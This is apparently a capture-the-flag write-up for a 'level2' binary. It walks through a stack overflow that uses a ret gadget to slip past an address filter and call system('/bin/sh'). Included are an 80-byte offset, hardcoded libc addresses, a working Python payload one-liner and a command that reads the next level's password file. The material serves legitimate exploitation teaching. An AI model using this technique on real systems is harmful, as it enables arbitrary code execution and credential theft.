# Level2 – Step-by-Step Exploit Guide

# Introduction

This guide describes the process used to exploit a buffer overflow vulnerability in the `level2` executable. The procedure relies on Return-Oriented Programming (ROP) techniques to bypass a custom security filter and redirect execution flow into `libc`.

The objective is to execute `system("/bin/sh")` and obtain shell access.

---

# Exploit Overview

The `level2` challenge is solved through a stack-based buffer overflow combined with a Return-Oriented Programming (ROP) bypass.

Unlike previous levels, the binary contains a protection mechanism that prevents direct jumps to memory addresses beginning with `0xb`.

Because `libc` functions such as `system()` reside inside the `0xb...` memory range, a standard ret2libc attack is blocked.

To bypass this restriction, execution is first redirected to a `ret` instruction located inside the executable itself. The `ret` instruction then redirects execution to `system()` after the security check has already passed.

---

# Type of Exploit

## Return-Oriented Programming (ROP)

The vulnerability exploited in this challenge is a stack-based buffer overflow allowing execution flow manipulation through stack corruption.

The binary allows overwriting of:

- local stack variables
- the saved Frame Pointer (`EBP`)
- the saved Return Address (`EIP`)

A ROP gadget is used to bypass the binary's address validation filter.

---

# Step-by-Step Exploitation

## Step 0 – Determine the Buffer Offset

The exact distance between the beginning of the input buffer and the saved Return Address (`EIP`) must first be identified.

Through stack analysis and debugging, the offset is determined to be:

```text
80 bytes
```

This means that 80 bytes of input are required before the saved instruction pointer is overwritten.

---

## Step 1 – Analyze the Security Filter

The executable validates the overwritten return address before execution continues.

The protection logic behaves similarly to:

```c
if ((ret_address & 0xb0000000) == 0xb0000000)
{
    printf("(%p)\n", ret_address);
    exit(1);
}
```

This prevents direct jumps into memory regions beginning with:

```text
0xb...
```

Because `libc` resides in this range, direct execution of `system()` is blocked.

---

## Step 2 – Locate a Valid `ret` Gadget

A `ret` instruction located inside the executable itself must be identified.

Because executable code resides in the `0x08...` memory range, it passes the security filter.

The selected gadget address is:

```text
0x0804853e
```

This gadget acts as a trampoline that redirects execution after the validation check succeeds.

---

## Step 3 – Locate the Address of `system()`

The address of the `system()` function inside `libc` must be identified.

Address used:

```text
0xb7e6b060
```

This function will execute shell commands.

---

## Step 4 – Locate the `"/bin/sh"` String

A valid pointer to the `"/bin/sh"` string must be supplied as the first argument to `system()`.

Address used:

```text
0xb7f8cc58
```

---

## Step 5 – Convert Addresses to Little-Endian Format

Because the binary is compiled for the `elf32-i386` architecture, all memory addresses must be written in little-endian byte order.

| Address | Little-Endian Representation |
|---|---|
| `0x0804853e` | `\x3e\x85\x04\x08` |
| `0xb7e6b060` | `\x60\xb0\xe6\xb7` |
| `0xb7f8cc58` | `\x58\xcc\xf8\xb7` |

---

## Step 6 – Construct the Payload

The exploit payload must be carefully aligned so that execution flow continues correctly after the ROP gadget executes.

Payload structure:

| Offset | Content | Description |
|---|---|---|
| `0 - 79` | `"A" * 80` | Buffer padding |
| `80 - 83` | `0x0804853e` | Overwritten EIP (`ret` gadget) |
| `84 - 87` | `0xb7e6b060` | Address of `system()` |
| `88 - 91` | `"JUNK"` | Fake return address |
| `92 - 95` | `0xb7f8cc58` | Pointer to `"/bin/sh"` |

---

## Step 7 – Execute the Exploit Payload

The payload may be generated using Python and piped into the executable.

Example command:

```bash
(python -c 'import struct, sys; \
ret = struct.pack("<I", 0x0804853e); \
sys_addr = struct.pack("<I", 0xb7e6b060); \
sh_ptr = struct.pack("<I", 0xb7f8cc58); \
payload = "A"*80 + ret + sys_addr + "JUNK" + sh_ptr; \
sys.stdout.write(payload)'; cat) | ./level2
```

---

## Payload Breakdown

| Component | Purpose |
|---|---|
| `"A"*80` | Reaches the saved EIP |
| `ret` gadget | Bypasses the address filter |
| `system()` | Executes shell commands |
| `"JUNK"` | Placeholder return address |
| `"/bin/sh"` pointer | Argument passed to `system()` |

---

## Step 8 – Retrieve the Password

After successful exploitation, an interactive shell is spawned.

The password for the next level may then be retrieved.

Example command:

```bash
cat /home/user/.pass
```

The password should then be recorded for use in the next level.

---

# Technical Explanation

## Stack Layout Before Overflow

```text
| Buffer              |
| Saved EBP           |
| Saved Return Address|
```

---

## Stack Layout After Overflow

```text
| AAAAAAAAAAAAAAAA... |
| Overwritten EBP     |
| 0x0804853e          |
| 0xb7e6b060          |
| JUNK                |
| 0xb7f8cc58          |
```

After the vulnerable function returns:

1. Execution jumps to the `ret` gadget.
2. The `ret` instruction pops the next stack value into EIP.
3. Execution continues at `system()`.
4. `system("/bin/sh")` executes.

---

# Why the Exploit Works

The exploit succeeds because:

- the program does not validate input length
- stack memory corruption is possible
- execution flow can be redirected
- the security filter validates only the first jump
- the ROP gadget performs an additional uncontrolled jump

The protection mechanism fails because it does not account for chained execution through ROP instructions.

---

# Security Weaknesses

The executable demonstrates several common security weaknesses:

| Weakness | Impact |
|---|---|
| Stack buffer overflow | Enables EIP overwrite |
| Incomplete address filtering | Allows indirect libc execution |
| No stack canaries | Stack corruption remains undetected |
| No ASLR | Predictable memory addresses |
| No PIE | Static executable addresses |

---

# Exploit Classification

| Category | Classification |
|---|---|
| Exploit Type | Stack Buffer Overflow |
| Technique | Return-Oriented Programming |
| Method | ROP Filter Bypass |
| Target | Saved Return Address |
| Architecture | ELF32 i386 |
| Memory Corruption | Yes |
| Shell Spawn | Yes |

---

# Conclusion

This challenge demonstrates how incomplete security mechanisms can be bypassed using Return-Oriented Programming techniques.

By:

- overflowing the stack
- overwriting the saved Return Address
- redirecting execution through a trusted `ret` instruction
- chaining execution into `system("/bin/sh")`

the custom address validation filter is successfully bypassed.

This exploit highlights how attackers can abuse legitimate instructions already present inside executable code to circumvent security checks and gain arbitrary code execution.